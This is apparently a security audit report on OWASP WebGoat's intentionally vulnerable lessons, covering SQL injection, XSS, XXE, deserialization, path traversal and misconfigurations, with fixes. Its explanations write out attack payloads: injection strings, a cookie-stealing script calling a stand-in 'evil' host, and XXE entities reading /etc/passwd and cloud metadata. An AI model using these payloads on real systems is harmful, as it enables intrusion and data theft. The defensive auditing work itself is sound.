- **Explanation**: Internal exception details (raw `e.getMessage()`) are returned verbatim to the client in both catch blocks (lines 78–83 and 90–92). This discloses backend internals such as the database engine, table/column names, and query structure, giving an attacker the feedback needed to refine SQL injection payloads and enumerate the schema.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unparameterized `userid` request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
public AttackResult completed(@RequestParam String userid, @RequestParam String login_count)
    throws IOException {
  return injectableQuery(login_count, userid);
}

protected AttackResult injectableQuery(String login_count, String accountName) {
  String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although `login_count` is safely bound via `PreparedStatement.setInt(1, count)`, the `userid` request parameter (`accountName`) is concatenated directly into the SQL string before the statement is prepared. An attacker can supply arbitrary SQL in `userid`, e.g. `userid=1 OR 1=1` to bypass the filter and dump all rows, or `userid=0 UNION SELECT ... FROM <other_table>--` to exfiltrate data from arbitrary tables. Because the query results are rendered back to the attacker via `SqlInjectionLesson5a.writeTable(results, resultsMetaData)` in the response output (lines 75, 83, 88), the endpoint is fully exploitable for data extraction, not just blind injection. Impact: unauthorized read access to the database contents accessible to the application's DB account.

### [LOW] SQL error messages and attacker input reflected back to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException sqle) {

  return failed(this)
      .output(
          sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
      .build();
}
```
- **Explanation**: Raw `SQLException` messages (and the attacker-controlled `login_count` string, echoed unvalidated in the failure path at lines 55–62 and in every "Your query was" output) are returned verbatim in the HTTP response. Database error text typically discloses the DBMS type, table/column names, and syntax details, which directly facilitates crafting and refining the SQL injection payload above and may leak internal schema information to unauthenticated-or-low-privilege users probing the endpoint.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
@PostMapping("/SqlInjection/attack8")
@ResponseBody
public AttackResult completed(@RequestParam String name, @RequestParam String auth_tan) {
  return injectableQueryConfidentiality(name, auth_tan);
}

protected AttackResult injectableQueryConfidentiality(String name, String auth_tan) {
  ...
  String query =
      "SELECT * FROM employees WHERE last_name = '"
          + name
          + "' AND auth_tan = '"
          + auth_tan
          + "'";
  ...
  ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The untrusted request parameters `name` and `auth_tan` are concatenated directly into the SQL statement with no parameterization or escaping. An attacker sends `POST /SqlInjection/attack8` with `name=' OR 1=1 -- ` (URL-encoded) to make the WHERE clause always true; the full result set — including every employee's `auth_tan` — is returned to the attacker in the response (`generateTable` renders all rows/columns). `UNION SELECT` payloads allow reading arbitrary tables in the database, and depending on the JDBC driver/backend configuration, further techniques (e.g., stacked queries, writing via the updatable result set) can compromise data integrity. This is a complete confidentiality/integrity breach of the application database.

### [LOW] SQL injection sink in access-log INSERT with fragile hand-rolled sanitization
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:138`
- **CWE**: CWE-89
- **Evidence**:
```
public static void log(Connection connection, String action) {
  action = action.replace('\'', '"');
  ...
  String logQuery =
      "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
  ...
  statement.executeUpdate(logQuery);
```
- **Explanation**: The executed query — which embeds the raw, attacker-controlled `name`/`auth_tan` input — is passed to `log()` and concatenated into an `INSERT` statement. The only defense is replacing single quotes with double quotes, a hand-rolled blacklist sanitizer. It currently blocks the trivial quote-breakout, but it is a live taint-to-SQL sink that breaks under backslash-escape semantics (e.g., MySQL with backslash escapes enabled, where a trailing `\` in the payload alters string-literal parsing) or any change to the surrounding statement, and it stores attacker-controlled content for potential second-order use. Prepared statements should be used here as well.

### [LOW] HTML injection (XSS) via unencoded database values and exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
...
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: The HTTP response body is built as raw HTML (the WebGoat UI renders the `output` field as HTML), but database cell values and raw `SQLException` messages are embedded without HTML encoding. Database error messages commonly echo fragments of the attacker's input (e.g., MySQL's `...near '<payload>'...`), giving a reflected injection path. Combined with the SQL injection above, an attacker can `INSERT` markup such as `<img src=x onerror=...>` into an employees column; any user whose lesson query returns that row has the payload rendered, executing attacker JavaScript in their authenticated WebGoat session (stored XSS in multi-user deployments). All dynamic values should be HTML-encoded before insertion into the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection via concatenation of request parameters into query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
SqlInjectionLesson8.log(connection, queryInjection);
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters (bound at line 44 via `@RequestParam`) are concatenated directly into the SQL statement, which is executed at line 65 with `statement.execute()`. An attacker can submit e.g. `name=Smith'--` or `auth_tan=' OR '1'='1'--` to bypass the `auth_tan` authentication check and manipulate query logic. Because the statement is executed on a connection with `CONCUR_UPDATABLE` and auto-commit disabled, an attacker can also inject stacked/UPDATE payloads (e.g. `'; UPDATE employees SET salary = 100000 WHERE auth_tan = '3SL99A'--`) to modify arbitrary data in the database, with changes committed on success (line 72). This allows unauthorized reading and modification of employee records. The fix is to use a `PreparedStatement` with bound parameters.

### [LOW] Information exposure through raw SQL exception message reflected to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:85-88`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
```
- **Explanation**: The raw `SQLException` message (which for HSQLDB typically includes the offending SQL statement and internal parser details) is returned verbatim in the HTTP response and concatenated into an HTML context without escaping. An attacker can trigger deliberate SQL errors with crafted input to extract database schema details (error-based enumeration) and inject markup into the response, aiding exploitation of the SQL injection flaw and potentially enabling reflected content injection in the rendered output.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization of attacker-controlled XML via XStream (Remote Code Execution)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The raw `payload` request parameter is passed directly to `xstream.fromXML()`. The `XStream` instance is created with default settings and never has the XStream security framework applied (no `XStream.addPermission(NoPermission.NONE)` / `allowTypes(...)`), so XStream will instantiate arbitrary classes named in the XML. This is the exact pattern of CVE-2013-7285 (which the code itself references in the comment on lines 49–50). An attacker sends a gadget-chain XML document to `POST /VulnerableComponents/attack1`, e.g. a `sorted-set`/`map` containing a `dynamic-proxy` with a `java.beans.EventHandler` handler whose target is a `java.lang.ProcessBuilder` (or Nashorn/`javax.imageio`-style gadgets depending on the classpath). During deserialization XStream invokes methods on the forged proxy, executing arbitrary OS commands with the application's privileges — full remote code execution. The "sanitization" on lines 34–40 (stripping `+`, `\r`, `\n`, `> `, ` <`) only reformats whitespace and provides zero protection against deserialization gadget payloads. Impact: unauthenticated (lesson-scoped) attacker achieves arbitrary code execution on the server.

### [LOW] Reflected internal exception details in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:44`
- **CWE**: CWE-209
- **Evidence**:
```
return failed(this).feedback("vulnerable-components.close").output(ex.getMessage()).build();
```
- **Explanation**: Raw exception messages from the XML parser/deserializer are echoed back to the client (also at line 56). Parser errors can disclose internal class names, library versions, file-system paths, and stack-level details that help an attacker fingerprint the backend and refine deserialization gadget chains. Impact is limited here because the message is reflected to the same requester, but it is an information-disclosure weakness that aids exploitation of the deserialization flaw above.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unsanitized `field1` echoed into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
if (XSS_PATTERN.test(field1)) {
  userSessionData.setValue("xss-reflected-5a-complete", "true");
  ...
  return success(this)
      .feedback("xss-reflected-5a-success-console")
      .output(cart.toString())
      .build();
  ...
} else {
  userSessionData.setValue("xss-reflected1-complete", "false");
  return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
}
```
- **Explanation**: The attacker-controlled request parameter `field1` (bound at line 49 via `@RequestParam`) is concatenated directly into an HTML string with no output encoding or sanitization, and the resulting `cart` is returned to the client in the response body via `.output(cart.toString())` — both on the success path (lines 77–86) and the failure path (line 89). The `XSS_PATTERN` regex (lines 31–34) is used only as lesson grading logic to decide success/failure; it never neutralizes input, and payloads that don't match it (e.g., `<img src=x onerror=alert(document.cookie)>`, `<svg onload=...>`) are still reflected verbatim in the failed-branch output. An attacker can craft a URL such as `GET /CrossSiteScripting/attack5a?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=<script>fetch('//evil/?c='+document.cookie)</script>&field2=x`; when a victim (the WebGoat user) renders the response, the injected JavaScript executes in the context of the victim's authenticated session, enabling session hijacking, cookie theft, and arbitrary actions on the victim's behalf.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java



## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in XML comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:74`
- **CWE**: CWE-611
- **Evidence**:
```
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The XML parser used to unmarshal attacker-supplied comment XML is only hardened when the caller passes `securityEnabled=true`; the `TODO fix me disabled for now` marker shows the secure configuration is effectively switched off. When the flag is false, `XMLInputFactory` runs with its defaults, so DTD processing and resolution of external entities are permitted. An attacker who controls the `xml` string posted to the comment endpoint can submit a document such as `<?xml version="1.0"?><!ENTITY xxe SYSTEM "file:///etc/passwd"><comment><text>&xxe;</text></comment>` and have the contents of local files (or internal URLs, e.g. `http://169.254.169.254/latest/meta-data/`) returned in the parsed `Comment`, yielding arbitrary file disclosure and SSRF against internal services. Additionally, even in the "secured" branch only `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` are cleared — DTD support (`XMLInputFactory.SUPPORT_DTD`) is never disabled, so entity-based attacks such as internal-entity expansion (XML bombs) are not fully mitigated.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via user-controlled XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
    try {
      Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The `/xxe/content-type` endpoint passes the raw, attacker-controlled request body to `comments.parseXml(commentStr, false)`. The `false` flag disables the parser's XXE protections (DOCTYPE/external entity resolution is permitted), so an attacker can submit XML such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`. The resolved entity content is stored in the comment (and echoed back, since `checkSolution` looks for filesystem directory names like `usr`, `etc`, `Windows` in `comment.getText()`), yielding arbitrary local file read on both Linux and Windows hosts. External entities can also target `http://`/`ftp://` URLs for SSRF against internal services, or use recursive entity expansion for denial of service. The exception path at lines 65–68 even returns the full parser stack trace (`output(error)`), which confirms entity resolution results/errors to the attacker and makes blind XXE trivially exploitable.

### [LOW] Full stack trace of internal exception returned in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    String error = ExceptionUtils.getStackTrace(e);
    attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML (or any other `Exception`) is caught and its complete stack trace is embedded in the response body via `output(error)`. An attacker can deliberately trigger malformed input to harvest internal class names, library versions, file system paths, and parser configuration details, which facilitates further attacks (e.g., identifying exploitable parser behavior or crafting valid payloads).

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint takes the raw request body (`@RequestBody String commentStr`) and parses it as XML with secure processing disabled — the `false` argument to `CommentsCache.parseXml` skips the DTD/external-entity hardening, so DOCTYPE declarations and external entities are resolved. An authenticated attacker can POST a document such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text><author>a</author></comment>`; the entity is expanded, and the file contents land in the comment text, which is stored and rendered back (the `checkSolution` logic at line 72 even matches the text against filesystem directory names like `usr`, `etc`, `var`, confirming the file-read oracle). External entities can also target `http://` URLs, enabling SSRF against internal services. The companion endpoint `/xxe/sampledtd` (lines 77-89) additionally serves a parameter-entity DTD template designed to exfiltrate local file contents out-of-band (`http://…/landing?text=%file;`), enabling blind XXE. Impact: arbitrary local file read (credentials, configuration, source code) and server-side request forgery from the application server.

### [LOW] Sensitive information disclosure via full stack trace in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception thrown while parsing or processing the user-supplied XML (malformed XML, parser feature errors, entity resolution failures) is caught and its complete Java stack trace is returned verbatim in the HTTP response body. This leaks internal package/class names, source file paths, parser configuration, and third-party library versions to the client, aiding reconnaissance and fingerprinting of the server environment before further attacks (e.g., refining the XXE payloads above).

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal in file upload allows arbitrary file write and delete
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
try (InputStream is = multipartFile.getInputStream()) {
  var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
  Files.deleteIfExists(destinationFile);
  Files.copy(is, destinationFile);
}
```
- **Explanation**: The client-controlled `multipartFile.getOriginalFilename()` is passed unsanitized to `Path.resolve()`. A multipart request whose filename contains `../` sequences (e.g. `../../../../etc/cron.d/pwn`) escapes the per-user directory, and an absolute filename (e.g. `/opt/webwolf/config/app.properties`) is adopted wholesale by `resolve()`. Since any authenticated user can call `/fileupload`, an attacker can write arbitrary content anywhere the WebWolf process has write permission (overwriting configuration, JARs, cron entries → remote code execution) and, via `Files.deleteIfExists()`, delete arbitrary files (DoS). The `/file-server-location` endpoint (see below) even hands the attacker the base path needed to craft precise traversal payloads.

### [MEDIUM] Unrestricted file upload with no type, extension, or content validation
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:72`
- **CWE**: CWE-434
- **Evidence**:
```
@PostMapping(value = "/fileupload")
public ModelAndView importFile(
    @RequestParam("file") MultipartFile multipartFile, Authentication authentication)
    throws IOException {
...
  Files.copy(is, destinationFile);
```
- **Explanation**: Any authenticated user can upload files of any type — there is no check on extension, content type, or file content before `Files.copy()`. The uploaded file is then exposed for download from the same origin via the link built at line 125 (`String.format("files/%s/%s", username, file.getName())`). Uploading an `.html`/`.svg`/`.js` file and luring a victim to its URL results in stored XSS on the WebWolf origin (session/cookie theft of other users), and the server can be abused as a free malware/phishing payload host.

### [LOW] Internal server filesystem path disclosed via HTTP endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: A simple `GET /file-server-location` returns the absolute on-disk directory where uploaded files are stored. This leaks internal server configuration (installation paths, OS layout) to users, which directly facilitates exploitation of the path-traversal write above and other attacks that require knowledge of server-side paths.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Stored XSS via user-uploaded files served inline from `/files/**`
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-79
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: This handler exposes the entire file-server directory (`${webwolf.fileserver.location}`, the destination of WebWolf's file-upload feature) as static resources under `/files/**`. Spring's `ResourceHttpRequestHandler` serves these files with content-type negotiation and no `Content-Disposition: attachment` or CSP headers, so an uploaded `.html` or `.svg` file containing JavaScript is rendered inline in the WebWolf origin. An attacker uploads such a file and sends the link `/files/<name>.html` to another authenticated user (e.g., an instructor/admin); the payload executes in the victim's authenticated WebWolf session, enabling session hijacking and actions on the victim's behalf. Because the handler maps the whole shared directory with no per-user scoping, every authenticated user can also retrieve files uploaded by any other user (cross-user information disclosure).

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored and verified in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-256
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — it is explicitly deprecated by Spring Security for exactly this reason. Every credential registered in WebWolf (via `UserService`/`AuthenticationManagerBuilder`) is persisted in cleartext and compared with a plain string match. Any read of the user store (SQL injection elsewhere, backup leak, database compromise) immediately yields valid login credentials for all users, and since WebWolf shares the user base with WebGoat, this enables credential reuse attacks. An attacker with any read access to the backing store obtains working accounts with no cracking effort required.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF protection disabled application-wide, every state-changing request is forgeable. A victim logged into WebWolf who visits an attacker-controlled page can be made to silently issue authenticated POSTs (file upload, `/requests`, logout) and form-login/logout actions, since no anti-CSRF token is required. This is amplified by the fact that the session cookie (`WEBWOLFSESSION`) has no `SameSite` protection configured here, so the attacker's cross-site requests carry the victim's session. Impact: actions performed as the victim without their consent, including planting files in the victim's WebWolf file space.

### [MEDIUM] Unauthenticated file upload and download endpoints (missing authorization)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-862
- **Evidence**:
```java
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Both `POST /files` (upload) and `GET /files/**` (download) are reachable without any authentication. Any anonymous internet client can upload arbitrary files to the server, turning WebWolf into free malware/phishing-content hosting, and can then retrieve any user's uploaded files by guessing/enumerating the per-user path under `/files/{user}/...` — including files other users uploaded for lesson exercises (e.g., stolen credentials, password-reset material). This is a broken access-control design: uploads and downloads of user data should require authentication and enforce per-user ownership.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive Spring Boot Actuator endpoints (env, configprops) exposed over the web
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The configuration deliberately widens actuator exposure beyond the secure default (health only) to include the `env` and `configprops` endpoints, and forces full detail in health output. Any client that can reach the actuator endpoints (no authentication/restriction for them is configured in this file) can read the complete application environment and configuration: database connection strings (line 18), the OAuth client secret (line 85), the keystore password (line 14), and any secrets injected via environment variables (`WEBGOAT_KEYSTORE_PASSWORD`, `WEBGOAT_OAUTH_CLIENTSECRET`, etc., depending on sanitizer settings). This information disclosure enables direct credential theft and targeted follow-up attacks against the application and its infrastructure.

### [MEDIUM] Hardcoded default TLS keystore password with keystore bundled in the artifact
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore is loaded from the application classpath (shipped inside the public JAR/repository, line 13) and its password falls back to the hardcoded, well-known value `password`. Any deployment that does not override *both* properties uses a TLS private key that is effectively public: an attacker can extract `goatkeystore.pkcs12` from the artifact, open it with `password`, and obtain the private key to impersonate the server or decrypt recorded TLS traffic (MITM). The same secret is also retrievable via the exposed `/actuator/env` endpoint.

### [LOW] TLS disabled by default — cleartext HTTP transport
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
...
webgoat.url=http://${webgoat.host}:${server.port}${server.servlet.context-path}
```
- **Explanation**: SSL is off unless the operator explicitly sets `WEBGOAT_SSLENABLED`, and the URL advertised to users (line 47) uses `http://`. In the default deployment (and in Docker, where the container binds `0.0.0.0`), login credentials, session cookies, and lesson traffic are transmitted unencrypted, allowing anyone on the network path to sniff or tamper with sessions via interception/MITM.

### [LOW] Stack traces always returned to clients in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Setting stack trace inclusion to `always` makes the error handler embed full Java stack traces in error responses (including the JSON error body returned by the application's many REST endpoints). An attacker can trigger errors (malformed input, invalid parameters) to harvest internal class names, source file paths, framework/library versions, and exception messages containing internal details, which substantially lowers the cost of finding exploitable weaknesses in the application.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password used to authenticate user `Jerry` against the `JWT/refresh/login` endpoint is hardcoded in JavaScript that is shipped to and executed in the browser. Any user (or attacker) can read the page source or the served static asset and extract the credential, then replay the login request directly to obtain a valid access token and refresh token for that account. Secrets must never be embedded in client-side code; authentication should be performed with user-supplied credentials sent from a controlled login form over TLS.

### [MEDIUM] JWT access and refresh tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage` (and later read back on lines 22, 31 and 35). Unlike cookies, `localStorage` is not protected by any `HttpOnly`/`SameSite` policy and is fully readable by any JavaScript running in the origin. A single XSS vulnerability (or a compromised third-party script) anywhere in the application lets an attacker exfiltrate both tokens, hijack the user's session, and — because the refresh token is also exposed — keep minting new access tokens even after the original one expires, defeating server-side revocation of the short-lived token. Tokens should be held in memory and/or in `HttpOnly`, `Secure`, `SameSite` cookies instead.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS — unsanitized server response rendered as HTML in feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-181`
- **CWE**: CWE-79
- **Evidence**:
```
            removeSlashesFromJSON: function (str) {
                // slashes are leftover escapes from JSON serialization by server
                // for every two char sequence starting with backslash,
                // replace them in the text with second char only
                return str.replace(/\\(.)/g, "$1");
            },

            renderFeedback: function (feedback) {
                var s = this.removeSlashesFromJSON(feedback);
                this.$curFeedback.html(polyglot.t(s) || "");
                this.$curFeedback.show(400)

            },

            renderOutput: function (output) {
                var s = this.removeSlashesFromJSON(output);
                this.$curOutput.html(polyglot.t(s) || "");
                this.$curOutput.show(400)
            },
```
- **Explanation**: The `feedback` and `output` values from the assignment AJAX response (`onSuccessResponse`, lines 120-121) are inserted into the DOM with jQuery `.html()` (an `innerHTML` sink) without any sanitization. Assignment endpoints routinely echo user-supplied input back in `output`/`feedback`, so a payload such as `<img src=x onerror=alert(document.cookie)>` submitted through an attack form is rendered as live HTML when the response arrives. Additionally, `removeSlashesFromJSON` strips backslash escapes (`\<` becomes `<`), actively undoing any server-side backslash escaping and guaranteeing raw markup reaches the sink. An attacker can craft a link/request that causes a victim's browser to submit such a payload (or exploit any endpoint that stores/reflects one user's input viewed by another), achieving arbitrary JavaScript execution in the victim's authenticated WebGoat session — allowing assignment manipulation, session actions, or credential theft.

### [MEDIUM] XSS — raw HTTP 403 error body rendered as HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:154-158`
- **CWE**: CWE-79
- **Evidence**:
```
            onErrorResponse: function (data, b, c) {
                console.error(data);
            	if (data.status == 403) {
            		this.renderFeedback(data.responseText);
            	}
```
- **Explanation**: On any HTTP 403 response, the raw response body (`data.responseText`) is passed to `renderFeedback`, which injects it via `.html()` with no sanitization. If the 403 body contains any attacker-influenced content — e.g., an endpoint echoing submitted values in its error payload, or an intermediary/proxy-generated error page reflecting the request — that content executes as HTML/JavaScript in the user's session. Exploitability depends on the 403 body being attacker-controllable, hence MEDIUM rather than HIGH, but the sink itself performs no escaping or validation.
